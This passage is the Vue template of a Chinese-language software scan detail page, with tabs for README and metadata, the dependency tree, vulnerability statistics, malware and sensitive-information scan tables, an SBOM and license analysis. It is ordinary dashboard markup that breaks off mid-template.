<template>
  <div class="detail-page" :class="{ 'has-check': showSidebar }">
  <div class="detail">
    <!-- ====== 英雄区 ====== -->
    <section class="hero-card">
      <div class="hero-badge">
        <span class="hero-badge-text">软件扫描详情</span>
      </div>
      <div class="hero-body">
        <div class="hero-lead">
          <h1 class="hero-title">{{ displayPkg.name || '软件名称' }}</h1>
          <div class="hero-tag-row">
            <span class="hero-tag"><em>版本：</em>{{ displayPkg.version || '—' }}</span>
            <span class="hero-tag"><em>集成风险：</em>{{ licRiskLevel }}</span>
            <span class="hero-tag"><em>数据来源：</em>HUAWEI</span>
            <span class="hero-tag">成熟期</span>
            <span class="hero-tag hero-tag--vuln">
              <em>漏洞数</em>
              <span class="hero-tag-count">{{ displayPkg.vulnCount ?? 0 }}</span>
            </span>
          </div>
        </div>
        <div class="hero-actions">
          <button type="button" class="btn btn-ghost" :disabled="!displayPkg.name">订阅 ▾</button>
          <button type="button" class="btn btn-primary btn-brand" :disabled="!displayPkg.name">下载</button>
          <button
            v-if="govItem"
            type="button"
            class="btn"
            :class="checkOpen ? 'btn-ghost' : 'btn-primary btn-brand'"
            @click="toggleCheck"
          >{{ checkOpen ? '收起基线核查' : '展开基线核查' }}</button>
        </div>
      </div>
    </section>

    <!-- ====== Tab 导航 ====== -->
    <div class="tabs">
      <button v-for="t in tabs" :key="t.key" type="button" class="tab"
        :class="{ 'is-active': activeTab === t.key }" @click="setTab(t.key)">
        {{ t.label }}
      </button>
    </div>

    <!-- ====== 软件介绍 Tab ====== -->
    <div v-show="activeTab === 'intro'" class="tab-panel">
      <!-- 只展示需求里给定的字段：
           ① 描述 | 使用指南（README 两个模块）
           ② 基本信息(4) | 源码地址(5) | 参考信息(7) -->
      <div class="sd-page">
        <!-- ① README（左） | 基本信息（右） -->
        <div class="sd-2col">
          <div class="sd-2col-left">
            <!-- 单个 README 卡片：完整 README 内容 -->
            <section class="sd-panel sd-panel--scroll sd-readme-panel">
              <div class="sd-card-hd">
                <span class="sd-card-bar" aria-hidden="true"></span>
                <h2 class="sd-card-title">README</h2>
              </div>
              <div class="sd-panel-body sd-readme-body" v-html="readmeHtml"></div>
            </section>
          </div>

          <div class="sd-2col-right">
          <!-- 基本信息 -->
          <section class="sd-panel">
            <div class="sd-card-hd">
              <span class="sd-card-bar" aria-hidden="true"></span>
              <h2 class="sd-card-title">基本信息</h2>
            </div>
            <dl class="sd-meta-dl">
              <div class="sd-meta-row"><dt>主语言类型</dt><dd>{{ displayPkg.language || '—' }}</dd></div>
              <div class="sd-meta-row"><dt>开发商</dt><dd>{{ displayPkg.author || '—' }}</dd></div>
              <div class="sd-meta-row"><dt>发布日期</dt><dd>{{ displayPkg.released || '—' }}</dd></div>
              <div class="sd-meta-row">
                <dt>开源许可证</dt>
                <dd class="sd-license-tags">
                  <template v-if="displayPkg.license?.names?.length">
                    <span class="badge badge-lic" v-for="lic in displayPkg.license.names" :key="lic">{{ lic }}</span>
                  </template>
                  <span v-else class="na-text">—</span>
                </dd>
              </div>
            </dl>
          </section>

          <!-- 源码地址 -->
          <section class="sd-panel">
            <div class="sd-card-hd">
              <span class="sd-card-bar" aria-hidden="true"></span>
              <h2 class="sd-card-title">源码地址</h2>
            </div>
            <dl class="sd-meta-dl">
              <div class="sd-meta-row">
                <dt>源码仓库</dt>
                <dd>
                  <a v-if="displayPkg.scm" :href="displayPkg.scm" target="_blank" rel="noopener noreferrer" class="link-text sd-ellipsis" :title="displayPkg.scm">{{ displayPkg.scm }}</a>
                  <span v-else class="na-text">—</span>
                </dd>
              </div>
              <div class="sd-meta-row">
                <dt>源码包下载</dt>
                <dd class="sd-meta-links">
                  <template v-if="displayPkg.sourcePkgList?.length">
                    <a
                      v-for="p in displayPkg.sourcePkgList"
                      :key="p.href"
                      :href="p.href"
                      target="_blank"
                      rel="noopener noreferrer"
                      class="sd-chip-link"
                    >{{ p.label }}</a>
                  </template>
                  <span v-else class="na-text">—</span>
                </dd>
              </div>
              <div class="sd-meta-row">
                <dt>签名</dt>
                <dd>
                  <a v-if="displayPkg.signUrl" :href="displayPkg.signUrl" target="_blank" rel="noopener noreferrer" class="link-text">下载签名</a>
                  <span v-else class="na-text">—</span>
                </dd>
              </div>
              <div class="sd-meta-row">
                <dt>来源地址</dt>
                <dd>
                  <a v-if="displayPkg.sourceUrl" :href="displayPkg.sourceUrl" target="_blank" rel="noopener noreferrer" class="link-text sd-ellipsis" :title="displayPkg.sourceUrl">{{ displayPkg.sourceUrl }}</a>
                  <span v-else class="na-text">—</span>
                </dd>
              </div>
              <div class="sd-meta-row">
                <dt>版权报告</dt>
                <dd>
                  <a v-if="displayPkg.copyrightUrl" :href="displayPkg.copyrightUrl" target="_blank" rel="noopener noreferrer" class="link-text">{{ displayPkg.name }} {{ displayPkg.version }} 版权报告</a>
                  <span v-else class="na-text">—</span>
                </dd>
              </div>
            </dl>
          </section>

          <!-- 参考信息 -->
          <section class="sd-panel">
            <div class="sd-card-hd">
              <span class="sd-card-bar" aria-hidden="true"></span>
              <h2 class="sd-card-title">参考信息</h2>
            </div>
            <dl class="sd-meta-dl">
              <div class="sd-meta-row"><dt>代码量</dt><dd>{{ displayPkg.codeLines != null ? displayPkg.codeLines + ' KL' : '—' }}</dd></div>
              <div class="sd-meta-row">
                <dt>漏洞数</dt>
                <dd>
                  <!-- 与「供应链漏洞 / 0Day 漏洞」两个页签同源，避免同页两套数字 -->
                  <span
                    class="sd-val"
                    :class="vulnAll.length > 0 ? 'sd-val--risk' : 'sd-val--ok'"
                  >{{ vulnAll.length }}</span>
                </dd>
              </div>
              <div class="sd-meta-row"><dt>软件生命力</dt><dd>{{ displayPkg.vitality || '—' }}</dd></div>
              <div class="sd-meta-row"><dt>社区EOL日期</dt><dd>{{ displayPkg.eolDate || '—' }}</dd></div>
              <div class="sd-meta-row"><dt>行业</dt><dd>{{ displayPkg.industry || '—' }}</dd></div>
              <div class="sd-meta-row"><dt>版本描述</dt><dd>{{ displayPkg.versionDesc || '—' }}</dd></div>
              <div class="sd-meta-row">
                <dt>集成风险</dt>
                <dd>
                  <span
                    class="sd-val"
                    :class="{
                      'sd-val--risk': displayPkg.integrationRisk === '高',
                      'sd-val--warn': displayPkg.integrationRisk === '中',
                    }"
                  >{{ displayPkg.integrationRisk || '—' }}</span>
                </dd>
              </div>
            </dl>
          </section>
          </div>
        </div>
      </div>
    </div>

    <!-- ====== 依赖关系 Tab ====== -->
    <div v-show="activeTab === 'deps'" class="tab-panel">
      <!-- 组件统计 + 组件遴选入口（仅治理上下文可用，范围＝当前软件版本） -->
      <div v-if="govItem" class="dep-stats-bar">
        <span class="dep-stat">组件总数 <b>{{ depStats2.total }}</b></span>
        <span class="dep-stat">直接依赖 <b>{{ depStats2.direct }}</b></span>
        <span class="dep-stat">间接依赖 <b>{{ depStats2.transitive }}</b></span>
        <span class="dep-stat">已入库 <b>{{ depStats2.asset }}</b></span>
        <span class="dep-stat">治理中 <b>{{ depStats2.running }}</b></span>
        <span class="dep-stat">未治理 <b>{{ depStats2.none }}</b></span>
        <button type="button" class="dep-pick-btn" @click="openComponentGovernance">组件遴选</button>
      </div>
      <div class="deps-layout">
        <!-- 依赖关系树 (左列) -->
        <div class="info-card-fill info-card-fill--tree">
          <div class="card-header">
            <span class="card-header-ico">⊞</span>
            <span class="card-title">依赖关系树</span>
            <span class="card-badge">{{ depAll.length }} 个组件</span>
          </div>
          <div class="dep-tree-table">
            <!-- 表头 -->
            <div class="dep-th-row">
              <span class="dep-th dep-th--name">组件版本名称</span>
              <span class="dep-th">groupId</span>
              <span class="dep-th">PackageName</span>
              <span class="dep-th">版本</span>
              <span class="dep-th">编程语言</span>
              <span class="dep-th">所属软件</span>
              <span class="dep-th dep-th--op">操作</span>
            </div>
            <!-- 根节点行 -->
            <div class="dep-tr dep-tr--root">
              <span class="dep-td dep-td--name">
                <span class="tree-dot tree-dot--root"></span>
                {{ displayPkg.name }}
                <span class="dep-root-ver">v{{ displayPkg.version }}</span>
              </span>
              <span class="dep-td"></span>
              <span class="dep-td"></span>
              <span class="dep-td dep-td--ver">v{{ displayPkg.version }}</span>
              <span class="dep-td"></span>
              <span class="dep-td"></span>
              <span class="dep-td dep-td--op"></span>
            </div>
            <!-- 分组 + 叶子行 -->
            <template v-for="g in depTree" :key="g.group">
              <div class="dep-tr dep-tr--group" @click="toggleGroup(g.group)">
                <span class="dep-td dep-td--name">
                  <span class="tree-caret" :class="{ 'is-open': isGroupOpen(g.group) }">▸</span>
                  {{ g.group }}
                </span>
                <span class="dep-td"></span>
                <span class="dep-td"></span>
                <span class="dep-td"></span>
                <span class="dep-td"></span>
                <span class="dep-td"></span>
                <span class="dep-td dep-td--op dep-group-count">{{ g.items.length }} 项</span>
              </div>
              <template v-if="isGroupOpen(g.group)">
                <div class="dep-tr dep-tr--leaf" v-for="d in g.items" :key="d.id"
                  :class="{ 'is-selected': selectedDep?.id === d.id }" @click="selectDep(d)">
                  <span class="dep-td dep-td--name dep-leaf-name">
                    <span class="dep-indent"></span>
                    {{ d.component_name }}
                    <span
                      class="dep-state"
                      :class="'is-' + depState(d)"
                      :title="GLOBAL_STATE_LABEL[depState(d)]"
                    >{{ GLOBAL_STATE_LABEL[depState(d)] }}</span>
                  </span>
                  <span class="dep-td dep-td--mono">{{ d.group_id }}</span>
                  <span class="dep-td">{{ d.artifact_id }}</span>
                  <span class="dep-td dep-td--mono" :class="{ 'is-unknown': d.version === 'UNKNOWN' }">{{ d.version }}</span>
                  <span class="dep-td">{{ d.language }}</span>
                  <span class="dep-td">{{ d.software_name }}</span>
                  <span class="dep-td dep-td--op">
                    <a href="#" class="dep-download-btn" @click.prevent>下载</a>
                  </span>
                </div>
              </template>
            </template>
          </div>
        </div>
      </div>
    </div>

    <!-- ====== 漏洞信息 Tab ====== -->
    <div v-show="activeTab === 'vuln'" class="tab-panel">
      <!-- 供应链漏洞状态提示条（仅供应链口径；0Day 已独立成页签） -->
      <div class="vuln-tip" :class="{ 'is-clean': vulnList.length === 0 }">
        <span class="vuln-tip-ico" aria-hidden="true">{{ vulnList.length === 0 ? '✓' : '▲' }}</span>
        <div class="vuln-tip-body">
          <p class="vuln-tip-title">
            {{ vulnList.length === 0 ? '未检测到供应链漏洞' : `检测到 ${vulnList.length} 个供应链漏洞` }}
          </p>
          <p class="vuln-tip-text" v-if="vulnList.length > 0">
            其中超危 {{ vulnDataSupply.critical }} 个、高危 {{ vulnDataSupply.high }} 个、中危 {{ vulnDataSupply.medium }} 个、低危 {{ vulnDataSupply.low }} 个，
            请重点关注高危及以上漏洞，建议及时升级至修复版本。
          </p>
          <p class="vuln-tip-text" v-else>
            当前版本未检测到供应链已知漏洞；0Day 情报请查看「0Day 漏洞」页签。
          </p>
        </div>
      </div>

      <!-- 漏洞概览：供应链口径 -->
      <div class="info-card-fill info-card-fill--wide vuln-summary">
        <div class="card-header">
          <span class="card-header-ico">◉</span>
          <span class="card-title">漏洞概览</span>
          <span class="card-badge">共 {{ vulnList.length }} 个</span>
        </div>
        <div class="vuln-summary-body">
          <!-- 左侧：四统计卡（2x2）+ 趋势条 -->
          <div class="vuln-summary-stats">
            <div class="stat-grid-2">
              <div class="stat-card stat-card--crit"><span class="stat-val">{{ vulnDataSupply.critical }}</span><span class="stat-lbl">超危</span></div>
              <div class="stat-card stat-card--high"><span class="stat-val">{{ vulnDataSupply.high }}</span><span class="stat-lbl">高危</span></div>
              <div class="stat-card stat-card--med"><span class="stat-val">{{ vulnDataSupply.medium }}</span><span class="stat-lbl">中危</span></div>
              <div class="stat-card stat-card--low"><span class="stat-val">{{ vulnDataSupply.low }}</span><span class="stat-lbl">低危</span></div>
            </div>
            <!-- 趋势微条 -->
            <div class="vuln-trend-bar">
              <div class="vuln-trend-seg crit" :style="{ width: vulnTrendPctSupply.critical + '%' }"></div>
              <div class="vuln-trend-seg high" :style="{ width: vulnTrendPctSupply.high + '%' }"></div>
              <div class="vuln-trend-seg med" :style="{ width: vulnTrendPctSupply.medium + '%' }"></div>
              <div class="vuln-trend-seg low" :style="{ width: vulnTrendPctSupply.low + '%' }"></div>
            </div>
          </div>
          <!-- 右侧：等级分布扇形图 -->
          <div class="vuln-summary-chart">
            <div ref="vulnSevChartRef" class="an-chart-box"></div>
          </div>
        </div>
      </div>

      <div class="card-grid-2col">
        <div class="info-card-fill info-card-fill--wide" v-if="vulnList.length">
          <div class="card-header">
            <span class="card-header-ico">☰</span>
            <span class="card-title">供应链漏洞列表</span>
            <span class="card-badge">点击行查看详情</span>
          </div>
          <div class="vuln-list-item" v-for="v in vulnList" :key="v.id" @click="openVulnDetail(v)">
            <span class="vuln-level" :class="'level--' + v.level">{{ v.levelLabel }}</span>
            <span class="vuln-id">{{ v.cve_id }}</span>
            <span class="vuln-desc">{{ v.vuln_name }}</span>
            <span class="vuln-cvss" v-if="v.cvss_score != null">CVSS {{ v.cvss_score }}</span>
            <span class="vuln-more">›</span>
          </div>
        </div>
        <!-- 无漏洞时的骨架 -->
        <div class="info-card-fill info-card-fill--wide" v-else>
          <div class="card-header">
            <span class="card-header-ico">☰</span>
            <span class="card-title">供应链漏洞列表</span>
          </div>
          <div class="vuln-sk-list">
            <div class="sk-vuln-row" v-for="i in 4" :key="i">
              <span class="sk-block sk-block--lvl"></span>
              <span class="sk-block sk-block--id"></span>
              <span class="sk-block sk-block--desc"></span>
              <span class="sk-block sk-block--st"></span>
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- ====== 恶意代码 Tab ====== -->
    <div v-show="activeTab === 'safety'" class="tab-panel">
      <div class="security-subtabs" role="tablist" aria-label="安全检测类型">
        <button type="button" :class="{ 'is-active': activeSecurityTab === 'malware' }" @click="setSecurityTab('malware')">恶意代码</button>
        <button type="button" :class="{ 'is-active': activeSecurityTab === 'sensitive' }" @click="setSecurityTab('sensitive')">敏感信息</button>
        <button type="button" :class="{ 'is-active': activeSecurityTab === 'bad-info' }" @click="setSecurityTab('bad-info')">不良信息</button>
      </div>

      <div v-show="activeSecurityTab === 'malware'" class="security-subpanel">
      <div class="card-grid-2col">
        <!-- 检测结果列表 (全宽) -->
        <div class="info-card-fill info-card-fill--wide">
          <div class="card-header security-card-header">
            <span class="card-title">恶意代码扫描</span>
            <input
              v-model="malwareFilters.keyword"
              type="search"
              class="security-file-search"
              placeholder="请输入文件名称进行搜索"
              aria-label="搜索恶意代码文件"
            />
          </div>
          <div class="security-filter-row security-filter-row--malware">
            <select v-model="malwareFilters.category" aria-label="筛选缺陷类型"><option value="">全部缺陷类型</option><option v-for="v in malwareFilterOptions.category" :key="v">{{ v }}</option></select>
            <select v-model="malwareFilters.type" aria-label="筛选恶意类型"><option value="">全部恶意类型</option><option v-for="v in malwareFilterOptions.type" :key="v">{{ v }}</option></select>
            <select v-model="malwareFilters.severity" aria-label="筛选威胁等级"><option value="">全部威胁等级</option><option v-for="v in malwareFilterOptions.severity" :key="v">{{ v }}</option></select>
            <select v-model="malwareFilters.confidence" aria-label="筛选置信度"><option value="">全部置信度</option><option v-for="v in malwareFilterOptions.confidence" :key="v">{{ v }}</option></select>
            <button type="button" class="security-reset" @click="resetMalwareFilters">重置</button>
          </div>
          <div class="security-table-wrap">
            <table class="security-table">
              <thead><tr><th>文件名称</th><th>缺陷类型</th><th>恶意类型</th><th>恶意类型小类</th><th>威胁等级</th><th>置信度</th><th>检测结果</th></tr></thead>
              <tbody>
                <tr v-for="m in pagedMalwareList" :key="m.id" @click="openSecurityDetail(m, 'malware')">
                  <td><button type="button" class="security-file-link" @click.stop="openSecurityDetail(m, 'malware')">{{ m.fileName }}</button></td>
                  <td>{{ m.category }}</td><td>{{ m.type }}</td><td>{{ m.subtype }}</td>
                  <td><span class="security-severity" :class="'is-' + m.severityKey">{{ m.severity }}</span></td>
                  <td><span class="security-confidence" :class="'is-' + m.confidenceKey">{{ m.confidence }}</span></td>
                  <td>{{ m.result }}</td>
                </tr>
                <tr v-if="!pagedMalwareList.length"><td colspan="7" class="security-empty">暂无匹配的恶意代码记录</td></tr>
              </tbody>
            </table>
          </div>
          <div class="security-pager"><span>共 {{ filteredMalwareList.length }} 条</span><div><button type="button" :disabled="malwarePage <= 1" @click="malwarePage--">‹</button><span>{{ malwarePage }} / {{ malwareTotalPages }}</span><button type="button" :disabled="malwarePage >= malwareTotalPages" @click="malwarePage++">›</button><select v-model.number="malwarePageSize"><option :value="10">10条/页</option><option :value="20">20条/页</option></select></div></div>
        </div>
      </div>
      </div>

      <div v-show="activeSecurityTab === 'sensitive'" class="security-subpanel">
        <section class="info-card-fill info-card-fill--wide security-list-card">
          <div class="card-header security-card-header">
            <span class="card-title">敏感信息扫描</span>
            <input
              v-model="sensitiveFilters.keyword"
              type="search"
              class="security-file-search"
              placeholder="请输入文件名称进行搜索"
              aria-label="搜索敏感信息文件"
            />
          </div>
          <div class="security-filter-row security-filter-row--sensitive">
            <select v-model="sensitiveFilters.category" aria-label="筛选缺陷类型"><option value="">全部缺陷类型</option><option v-for="v in sensitiveFilterOptions.category" :key="v">{{ v }}</option></select>
            <select v-model="sensitiveFilters.type" aria-label="筛选敏感类型"><option value="">全部敏感类型</option><option v-for="v in sensitiveFilterOptions.type" :key="v">{{ v }}</option></select>
            <select v-model="sensitiveFilters.severity" aria-label="筛选威胁等级"><option value="">全部威胁等级</option><option v-for="v in sensitiveFilterOptions.severity" :key="v">{{ v }}</option></select>
            <select v-model="sensitiveFilters.confidence" aria-label="筛选置信度"><option value="">全部置信度</option><option v-for="v in sensitiveFilterOptions.confidence" :key="v">{{ v }}</option></select>
            <button type="button" class="security-reset" @click="resetSensitiveFilters">重置</button>
          </div>
          <div class="security-table-wrap">
            <table class="security-table">
              <thead><tr><th>文件名称</th><th>缺陷类型</th><th>敏感类型</th><th>敏感类型小类</th><th>威胁等级</th><th>置信度</th><th>检测结果</th></tr></thead>
              <tbody>
                <tr v-for="s in pagedSensitiveList" :key="s.id" @click="openSecurityDetail(s, 'sensitive')">
                  <td><button type="button" class="security-file-link" @click.stop="openSecurityDetail(s, 'sensitive')">{{ s.fileName }}</button></td>
                  <td>{{ s.category }}</td><td>{{ s.type }}</td><td>{{ s.subtype }}</td>
                  <td><span class="security-severity" :class="'is-' + s.severityKey">{{ s.severity }}</span></td>
                  <td><span class="security-confidence" :class="'is-' + s.confidenceKey">{{ s.confidence }}</span></td>
                  <td>{{ s.result }}</td>
                </tr>
                <tr v-if="!pagedSensitiveList.length"><td colspan="7" class="security-empty">暂无匹配的敏感信息记录</td></tr>
              </tbody>
            </table>
          </div>
          <div class="security-pager"><span>共 {{ filteredSensitiveList.length }} 条</span><div><button type="button" :disabled="sensitivePage <= 1" @click="sensitivePage--">‹</button><span>{{ sensitivePage }} / {{ sensitiveTotalPages }}</span><button type="button" :disabled="sensitivePage >= sensitiveTotalPages" @click="sensitivePage++">›</button><select v-model.number="sensitivePageSize"><option :value="10">10条/页</option><option :value="20">20条/页</option></select></div></div>
        </section>
      </div>

      <div v-show="activeSecurityTab === 'bad-info'" class="security-subpanel">
        <section class="info-card-fill info-card-fill--wide security-list-card">
          <div class="card-header security-card-header">
            <span class="card-title">不良信息扫描</span>
            <input
              v-model="badInfoFilters.keyword"
              type="search"
              class="security-file-search"
              placeholder="请输入文件名称进行搜索"
              aria-label="搜索不良信息"
            />
          </div>
          <div class="security-filter-row security-filter-row--bad">
            <select v-model="badInfoFilters.violationClass" aria-label="筛选违规大类"><option value="">全部违规大类</option><option v-for="v in badInfoFilterOptions.violationClass" :key="v">{{ v }}</option></select>
            <select v-model="badInfoFilters.subtype" aria-label="筛选违规子类"><option value="">全部违规子类</option><option v-for="v in badInfoFilterOptions.subtype" :key="v">{{ v }}</option></select>
            <select v-model="badInfoFilters.confidence" aria-label="筛选置信度区间">
              <option value="">全部置信度</option>
              <option value="high">高（≥ 80%）</option>
              <option value="mid">中（60% ~ 79%）</option>
              <option value="low">低（< 60%）</option>
            </select>
            <button type="button" class="security-reset" @click="resetBadInfoFilters">重置</button>
          </div>
          <div class="security-table-wrap">
            <table class="security-table security-table--bad">
              <thead><tr><th>文件名</th><th>违规大类</th><th>违规子类</th><th>置信度</th><th>命中关键词</th></tr></thead>
              <tbody>
                <tr v-for="item in pagedBadInfoList" :key="item.id" @click="openSecurityDetail(item, 'bad-info')">
                  <td><button type="button" class="security-file-link" @click.stop="openSecurityDetail(item, 'bad-info')">{{ item.fileName }}</button></td>
                  <td>{{ item.violationClass }}</td>
                  <td>{{ item.subtype }}</td>
                  <td><span class="security-confidence" :class="'is-' + item.confidenceKey">{{ item.confidence }}%</span></td>
                  <td :title="item.keyword">{{ item.ruleId }}</td>
                </tr>
                <tr v-if="!pagedBadInfoList.length"><td colspan="5" class="security-empty">暂无匹配的不良信息记录</td></tr>
              </tbody>
            </table>
          </div>
          <div class="security-pager"><span>共 {{ filteredBadInfoList.length }} 条</span><div><button type="button" :disabled="badInfoPage <= 1" @click="badInfoPage--">‹</button><span>{{ badInfoPage }} / {{ badInfoTotalPages }}</span><button type="button" :disabled="badInfoPage >= badInfoTotalPages" @click="badInfoPage++">›</button><select v-model.number="badInfoPageSize"><option :value="10">10条/页</option><option :value="20">20条/页</option></select></div></div>
        </section>
      </div>
    </div>

    <!-- ====== SBOM Tab ====== -->
    <div v-show="activeTab === 'sbom'" class="tab-panel">
      <div class="card-grid-2col">
        <!-- SBOM 概览 -->
        <div class="info-card-fill">
          <div class="card-header">
            <span class="card-header-ico">◫</span>
            <span class="card-title">软件物料清单概览</span>
            <span class="card-badge">共 {{ sbomData.total }} 个组件</span>
          </div>
          <div class="sbom-overview">
            <!-- 左：组件总数 hero -->
            <div class="sbom-hero">
              <span class="sbom-hero-num">{{ sbomData.total }}</span>
              <span class="sbom-hero-lbl">组件总数</span>
              <span class="sbom-hero-lic">许可证 {{ sbomData.licenses }} 个</span>
            </div>
            <!-- 右：依赖构成比例条 -->
            <div class="sbom-deps">
              <div class="sbom-dep-row">
                <span class="sbom-dep-dot sbom-dep-dot--direct"></span>
                <span class="sbom-dep-name">直接依赖</span>
                <span class="sbom-dep-num">{{ sbomData.direct }}</span>
                <span class="sbom-dep-pct">{{ sbomDirectPct }}%</span>
              </div>
              <div class="sbom-dep-row">
                <span class="sbom-dep-dot sbom-dep-dot--trans"></span>
                <span class="sbom-dep-name">传递依赖</span>
                <span class="sbom-dep-num">{{ sbomData.transitive }}</span>
                <span class="sbom-dep-pct">{{ 100 - sbomDirectPct }}%</span>
              </div>
              <div class="sbom-dep-bar">
                <div class="sbom-dep-fill" :style="{ width: sbomDirectPct + '%' }"></div>
              </div>
            </div>
          </div>
        </div>
        <!-- 风险分析（整合漏洞 + 依赖数据，与概览并排） -->
        <div class="info-card-fill">
          <div class="card-header">
            <span class="card-header-ico">▲</span>
            <span class="card-title">风险分析</span>
            <span class="card-badge">漏洞 + 依赖交叉分析</span>
          </div>
          <div class="sbom-risk-grid">
            <div class="sbom-risk-item" :class="{ 'sbom-risk-item--danger': sbomRiskStats.vulnTotal > 0 }">
              <span class="sbom-risk-ico" :class="sbomRiskStats.vulnTotal > 0 ? 'sbom-risk-ico--crit' : 'sbom-risk-ico--ok'">▲</span>
              <div class="sbom-risk-main">
                <span class="sbom-risk-num">{{ sbomRiskStats.vulnTotal }}</span>
                <span class="sbom-risk-lbl">漏洞总数</span>
              </div>
            </div>
            <div class="sbom-risk-item">
              <span class="sbom-risk-ico sbom-risk-ico--accent">◈</span>
              <div class="sbom-risk-main">
                <span class="sbom-risk-num">{{ sbomRiskStats.depTotal }}</span>
                <span class="sbom-risk-lbl">依赖组件</span>
              </div>
            </div>
            <div class="sbom-risk-item">
              <span class="sbom-risk-ico sbom-risk-ico--warn">▣</span>
              <div class="sbom-risk-main">
                <span class="sbom-risk-num">{{ sbomRiskStats.unknownDeps }}</span>
                <span class="sbom-risk-lbl">未知版本依赖</span>
              </div>
            </div>
          </div>
        </div>
        <!-- 组件清单 (全宽) -->
        <div class="info-card-fill info-card-fill--wide">
          <div class="card-header">
            <span class="card-header-ico">☰</span>
            <span class="card-title">组件清单</span>
            <span class="card-badge">{{ sbomList.length }} 条</span>
          </div>
          <div class="sbom-list-item" v-for="s in sbomList" :key="s.id">
            <span class="sbom-group mono-text">{{ s.group }}</span>
            <span class="sbom-artifact">{{ s.artifact }}</span>
            <span class="sbom-ver mono-text">{{ s.version }}</span>
            <span class="sbom-license">{{ s.license }}</span>
          </div>
        </div>
      </div>
    </div>

    <!-- ====== 许可证信息 Tab ====== -->
    <div v-show="activeTab === 'license'" class="tab-panel">
      <!-- 许可证概览 (全宽，仅多许可证时显示：单许可证时统计格无意义) -->
      <div class="info-card-fill info-card-fill--wide lic-summary" v-if="licList.length > 1">
        <div class="card-header">
          <span class="card-header-ico">©</span>
          <span class="card-title">许可证概览</span>
          <span class="card-badge">共 {{ licStats.total }} 个</span>
        </div>
        <div class="stat-grid-5">
          <div class="stat-card stat-card--accent lic-stat-card">
            <span class="stat-ico stat-ico--total">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><path d="M14 2v6h6"/></svg>
            </span>
            <span class="lic-stat-main">
              <span class="stat-val">{{ licStats.total }}</span>
              <span class="stat-lbl">许可证总数</span>
            </span>
          </div>
          <div class="stat-card stat-card--accent lic-stat-card">
            <span class="stat-ico stat-ico--ok">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><path d="M20 6L9 17l-5-5"/></svg>
            </span>
            <span class="lic-stat-main">
              <span class="stat-val">{{ licStats.approved }}</span>
              <span class="stat-lbl">已批准</span>
            </span>
          </div>
          <div class="stat-card stat-card--accent lic-stat-card">
            <span class="stat-ico stat-ico--warn">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><path d="M12 8v4M12 16h.01"/></svg>
            </span>
            <span class="lic-stat-main">
              <span class="stat-val">{{ licStats.pending }}</span>
              <span class="stat-lbl">未批准</span>
            </span>
          </div>
          <div class="stat-card stat-card--accent lic-stat-card">
            <span class="stat-ico stat-ico--type">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="3" width="7" height="7" rx="1"/><rect x="14" y="3" width="7" height="7" rx="1"/><rect x="3" y="14" width="7" height="7" rx="1"/><rect x="14" y="14" width="7" height="7" rx="1"/></svg>
            </span>
            <span class="lic-stat-main">
              <span class="stat-val">{{ licStats.typeCount }}</span>
              <span class="stat-lbl">许可证类型</span>
            </span>
          </div>
          <div class="stat-card stat-card--accent lic-stat-card">
            <span class="stat-ico" :class="'stat-ico--' + licRiskKey">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 9v4M12 17h.01"/><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/></svg>
            </span>
            <span class="lic-stat-main">
              <span class="stat-val" :class="'lic-risk-val lic-risk-val--' + licRiskKey">{{ licRiskLevel }}</span>
              <span class="stat-lbl">集成风险</span>
            </span>
          </div>
        </div>
      </div>
      <!-- 许可证分析（左侧属性占比环形图 + 右侧属性三卡，始终显示） -->
      <div class="info-card-fill info-card-fill--wide lic-analysis">
        <div class="card-header">
          <span class="card-header-ico">◈</span>
          <span class="card-title">许可证分析</span>
          <span class="card-badge">{{ licenseListRaw[0]?.name }}</span>
        </div>
        <div class="lic-analysis-body">
          <!-- 左：属性占比环形图（允许/受限/必要 数量占比） -->
          <div ref="licAttrChartRef" class="lic-attr-chart"></div>
          <!-- 右：允许/受限/必要 数量展示 -->
          <div class="lic-attr-counts">
            <div class="lic-attr-count" v-for="s in licAttrStruct" :key="s.key">
              <span class="lic-count-ico" :class="'lic-count-ico--' + s.key">{{ s.key === 'perm' ? '✓' : s.key === 'lim' ? '✕' : '!' }}</span>
              <span class="lic-attr-count-name">{{ s.label }}</span>
              <span class="lic-attr-count-num">{{ s.count }} 项</span>
              <span class="lic-attr-count-pct">{{ s.pct }}%</span>
            </div>
          </div>
        </div>
      </div>
      <!-- 单许可证：多卡片布局（信息卡 + 描述卡 + 属性三卡） -->
      <template v-if="licList.length === 1">
        <!-- 第一行：许可证信息 + 描述 -->
        <div class="card-grid-2col">
          <div class="info-card-fill">
            <div class="card-header">
              <span class="card-header-ico">©</span>
              <span class="card-title">许可证信息</span>
              <span class="badge" :class="licList[0].approvedClass">{{ licList[0].approvedLabel }}</span>
            </div>
            <dl class="info-dl">
              <div class="info-row"><dt>许可证名称</dt><dd>{{ licList[0].name }}</dd></div>
              <div class="info-row"><dt>许可证类型</dt><dd>{{ licList[0].type }}</dd></div>
              <div class="info-row"><dt>版本</dt><dd class="mono-text">{{ licDetailMap[licList[0].id]?.version || '—' }}</dd></div>
              <div class="info-row"><dt>批准状态</dt><dd><span class="badge" :class="licList[0].approvedClass">{{ licList[0].approvedLabel }}</span></dd></div>
            </dl>
          </div>
          <div class="info-card-fill">
            <div class="card-header">
              <span class="card-header-ico">❡</span>
              <span class="card-title">描述</span>
            </div>
            <p class="desc-text">{{ licDetailMap[licList[0].id]?.description || '暂无描述信息' }}</p>
          </div>
        </div>
        <!-- 第二行：属性三卡（允许 / 受限 / 必要） -->
        <div class="card-grid-3col">
          <div class="info-card-fill lic-attr-card">
            <div class="card-header">
